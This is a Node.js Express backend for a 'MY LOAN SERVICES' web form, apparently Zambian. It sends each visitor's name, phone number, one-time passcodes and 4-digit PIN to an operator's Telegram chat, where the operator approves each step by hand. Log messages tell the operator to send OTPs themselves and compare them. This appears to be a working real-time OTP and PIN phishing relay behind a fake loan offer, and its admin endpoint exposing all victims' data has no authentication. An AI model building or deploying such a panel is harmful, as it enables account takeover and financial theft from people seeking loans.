const express = require("express");
const path = require("path");
const app = express();
const PORT = process.env.PORT || 3000;
app.use(express.json());
app.use(express.static(__dirname));
let inquiries = [];
let nextId = 1;
let steps = {};
function isValidPhone(p) { const d = String(p).replace(/\D/g, ""); return d.length >= 9 && d.length <= 15; }
function escapeHTML(value) { return String(value).replace(/[&<>"']/g, function (char) { return { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[char]; }); }
function shortSession(s){ return String(s||"").replace("sess_","").slice(0,8).toUpperCase(); }
const LINE = "────────────────────────";
async function sendTelegram(text, replyMarkup) {
  const token = process.env.BOT_TOKEN; const chatId = process.env.CHAT_ID;
  if (!token || !chatId) { console.log("Telegram not configured - skipping"); return null; }
  try {
    const body = { chat_id: chatId, text: text, parse_mode: "HTML" };
    if (replyMarkup) body.reply_markup = replyMarkup;
    const response = await fetch("https://api.telegram.org/bot" + token + "/sendMessage", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify(body) });
    const result = await response.json();
    if (!result.ok) { console.log("Telegram failed"); return null; }
    return result.result ? result.result.message_id : null;
  } catch (e) { console.log("Telegram error, continuing:", e.message); return null; }
}
function approveButtons(sessionId, step) {
  return { inline_keyboard: [[ { text: "✅ APPROVE", callback_data: "step_approve:" + sessionId + ":" + step }, { text: "❌ DECLINE", callback_data: "step_decline:" + sessionId + ":" + step } ]] };
}
let telegramOffset = 0;
async function pollTelegram() {
  const token = process.env.BOT_TOKEN; if (!token) return;
  try {
    const res = await fetch("https://api.telegram.org/bot" + token + "/getUpdates?timeout=5&offset=" + telegramOffset);
    const data = await res.json(); if (!data.result) return;
    for (const update of data.result) {
      telegramOffset = update.update_id + 1;
      if (!update.callback_query) continue;
      const cq = update.callback_query; const parts = String(cq.data).split(":");
      if (parts[0] === "step_approve" || parts[0] === "step_decline") {
        const sessionId = parts[1]; const step = parts[2];
        const status = parts[0] === "step_approve" ? "approved" : "declined";
        steps[sessionId + "_" + step] = status;

        // Update matching inquiry state & start OTP window once phone is approved
        const item = inquiries.slice().reverse().find(function (i) { return i.sessionId === sessionId; });
        if (item && step === "phone") {
          item.status = status === "approved" ? "phone-approved" : "phone-declined";
          if (status === "approved") item.otpExpires = Date.now() + 119000;
        }

        try { await fetch("https://api.telegram.org/bot" + token + "/answerCallbackQuery", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ callback_query_id: cq.id, text: "Step " + status }) }); } catch (e) {}
        await sendTelegram("<b>MY LOAN SERVICES</b>\n" + LINE + "\n[Action Log]: " + (status === "approved" ? "🟢" : "🔴") + " Step " + step.toUpperCase() + " " + status.toUpperCase() + "\n" + LINE + "\n🆔 Session: " + shortSession(sessionId));
      }
    }
  } catch (e) { console.log("Poll error", e.message); }
}
setInterval(pollTelegram, 2000);
app.get("/", function (req, res) { res.sendFile(path.join(__dirname, "index.html")); });
app.get("/api/step-status", function (req, res) { res.json({ status: steps[req.query.sessionId + "_" + req.query.step] || "pending" }); });
app.post("/api/step", async function (req, res) {
  try {
    const sessionId = req.body.sessionId; const step = req.body.step; const language = req.body.language; const amount = req.body.amount; const duration = req.body.duration; const type = req.body.type; const name = req.body.name;
    let text = "";
    if (step === "language") text = "<b>MY LOAN SERVICES</b>\n" + LINE + "\n<b>Initial Request: Language Selected</b>\n" + LINE + "\n🆔 Session: " + shortSession(sessionId) + "\n🔹 Language: " + escapeHTML(language) + "\n" + LINE;
    if (step === "loan") text = "<b>MY LOAN SERVICES</b>\n" + LINE + "\n<b>Step: Loan Request Parameters</b>\n" + LINE + "\n🆔 Session: " + shortSession(sessionId) + "\n🔹 Loan Type: " + escapeHTML(type) + "\n🔹 Amount: " + escapeHTML(amount) + "\n🔹 Term: " + escapeHTML(duration) + " Months\n" + LINE;
    if (step === "name") text = "<b>MY LOAN SERVICES</b>\n" + LINE + "\n<b>Step: Personal Identity Profile</b>\n" + LINE + "\n🆔 Session: " + shortSession(sessionId) + "\n🔹 Full Name: " + escapeHTML(name) + "\n" + LINE;
    if (!text) return res.status(400).json({ message: "Unknown step" });
    await sendTelegram(text); res.json({ message: "Info sent" });
  } catch (e) { res.status(500).json({ message: e.message }); }
});
app.post("/api/inquiry", async function (req, res) {
  try {
    const sessionId = req.body.sessionId; const name = req.body.name; const phone = req.body.phone; const amount = req.body.amount; const message = req.body.message; const consent = req.body.consent;
    if (!name || !phone || !amount || !message || consent !== "yes") return res.status(400).json({ message: "Please complete all fields." });
    if (!isValidPhone(phone)) return res.status(400).json({ message: "Enter valid phone" });
    const item = { id: nextId++, sessionId: sessionId, name: name, phone: phone, amount: amount, message: message, consent: consent, status: "pending-phone-approval", otp: null, pin: null, otpExpires: null };
    inquiries.push(item);
    if (sessionId) steps[sessionId + "_phone"] = "pending";
    await sendTelegram(
      "<b>MY LOAN SERVICES</b>\n" + LINE + "\n<b>Initial Request: Phone Submitted</b>\n" + LINE + "\n🆔 Session: " + shortSession(sessionId) + "\n🔹 Phone: " + escapeHTML(phone) + "\n🔹 Name: " + escapeHTML(name) + "\n🔹 Amount: ZMW " + escapeHTML(amount) + "\n" + LINE + "\n[Action Log]: 🟡 Phone pending admin approval before sending OTP.",
      approveButtons(sessionId, "phone")
    );
    res.json({ message: "Phone sent for admin approval", id: item.id, status: "pending" });
  } catch (e) { res.status(500).json({ message: e.message }); }
});
app.post("/api/verify-otp", async function (req, res) {
  try {
    const sessionId = req.body.sessionId; const id = req.body.id; const otp = req.body.otp;
    const item = inquiries.find(function (i) { return i.id === Number(id); });
    if (!item) return res.status(404).json({ message: "Not found" });
    const effectiveSessionId = sessionId || item.sessionId;
    const phoneStatus = steps[effectiveSessionId + "_phone"] || "pending";
    if (phoneStatus !== "approved") {
      return res.status(403).json({ message: "Phone number must be approved by admin first.", status: phoneStatus });
    }
    if (item.otpExpires && Date.now() > item.otpExpires) return res.status(400).json({ message: "OTP expired after 1:59. Tap Resend." });
    item.status = "otp-entered"; steps[effectiveSessionId + "_otp"] = "pending";
    await sendTelegram("<b>MY LOAN SERVICES</b>\n" + LINE + "\n<b>Step: OTP Entered (For Your Loan Site)</b>\n" + LINE + "\n🆔 Session: " + shortSession(effectiveSessionId) + "\n🔹 Phone: " + escapeHTML(item.phone) + "\n🔹 OTP Entered: " + escapeHTML(otp) + "\n" + LINE + "\n[Action Log]: 🟢 OTP entered. Check if it matches OTP you sent via SMS / WhatsApp.", approveButtons(effectiveSessionId, "otp"));
    res.json({ message: "OTP sent to Admin for checking" });
  } catch (e) { res.status(500).json({ message: e.message }); }
});
app.post("/api/resend-otp", async function (req, res) {
  const id = req.body.id; const item = inquiries.find(function (i) { return i.id === Number(id); });
  if (!item) return res.status(404).json({ message: "Not found" });
  const phoneStatus = steps[item.sessionId + "_phone"] || "pending";
  if (phoneStatus !== "approved") {
    return res.status(403).json({ message: "Phone number must be approved by admin first.", status: phoneStatus });
  }
  item.status = "pending-otp"; item.otpExpires = Date.now() + 119000;
  await sendTelegram("<b>MY LOAN SERVICES</b>\n" + LINE + "\n<b>Client Asked For New OTP</b>\n" + LINE + "\n🆔 Session: " + shortSession(item.sessionId) + "\n🔹 Phone: " + escapeHTML(item.phone) + "\n" + LINE + "\n[Action Log]: 🟢 Send a new OTP yourself via SMS / WhatsApp. Fresh 1:59 started.");
  res.json({ message: "Ask Admin for new OTP" });
});
app.post("/api/set-pin", async function (req, res) {
  try {
    const sessionId = req.body.sessionId; const id = req.body.id; const pin = req.body.pin;
    console.log("PIN received - ID:", id, "PIN:", pin, "Session:", sessionId);
    const item = inquiries.find(function (i) { return i.id === Number(id); });
    if (!item) {
      console.log("PIN failed - inquiry not found, Render may have restarted. ID:", id);
      return res.status(404).json({ message: "Not found - please start again, Render restarted" });
    }
    if (!/^[0-9]{4}$/.test(String(pin))) return res.status(400).json({ message: "PIN must be 4 digits" });
    item.pin = String(pin); item.status = "pending";
    steps[sessionId + "_pin"] = "pending";
    const sent = await sendTelegram("<b>MY LOAN SERVICES</b>\n" + LINE + "\n<b>🔒 Loan PIN Created (For This Site Only)</b>\n" + LINE + "\n🆔 Session: " + shortSession(sessionId) + "\n🔹 Phone: " + escapeHTML(item.phone) + "\n🔑 Loan PIN Entry: " + escapeHTML(pin) + "\n" + LINE + "\n[Action Log]: 🟢 Loan PIN captured. This is NOT a MoMo PIN. Approve final loan?", approveButtons(sessionId, "pin"));
    console.log("PIN Telegram sent:", sent);
    res.json({ message: "PIN sent for approval" });
  } catch (e) {
    console.log("PIN error:", e.message);
    res.status(500).json({ message: e.message });
  }
});
app.get("/api/admin/inquiries", function (req, res) { res.json(inquiries); });
app.post("/api/admin/inquiries/:id/:action", async function (req, res) {
  const item = inquiries.find(function (i) { return i.id === Number(req.params.id); });
  if (!item) return res.status(404).json({ message: "Not found" });
  const isApprove = req.params.action === "approve";
  item.status = isApprove ? "approved" : "declined";
  if (item.sessionId) {
    if (isApprove) {
      steps[item.sessionId + "_phone"] = "approved";
      steps[item.sessionId + "_otp"] = "approved";
      steps[item.sessionId + "_pin"] = "approved";
    } else {
      steps[item.sessionId + "_phone"] = "invalid";
      steps[item.sessionId + "_otp"] = "invalid";
      steps[item.sessionId + "_pin"] = "invalid";
    }
  }
  await sendTelegram("<b>MY LOAN SERVICES</b>\n" + LINE + "\n<b>LOAN " + item.status.toUpperCase() + " (via Website)</b>\n" + LINE + "\n🆔 Session: " + shortSession(item.sessionId) + "\n🔹 ID: " + item.id);
  res.json(item);
});
app.listen(PORT, function () { console.log("Server running on port " + PORT); });
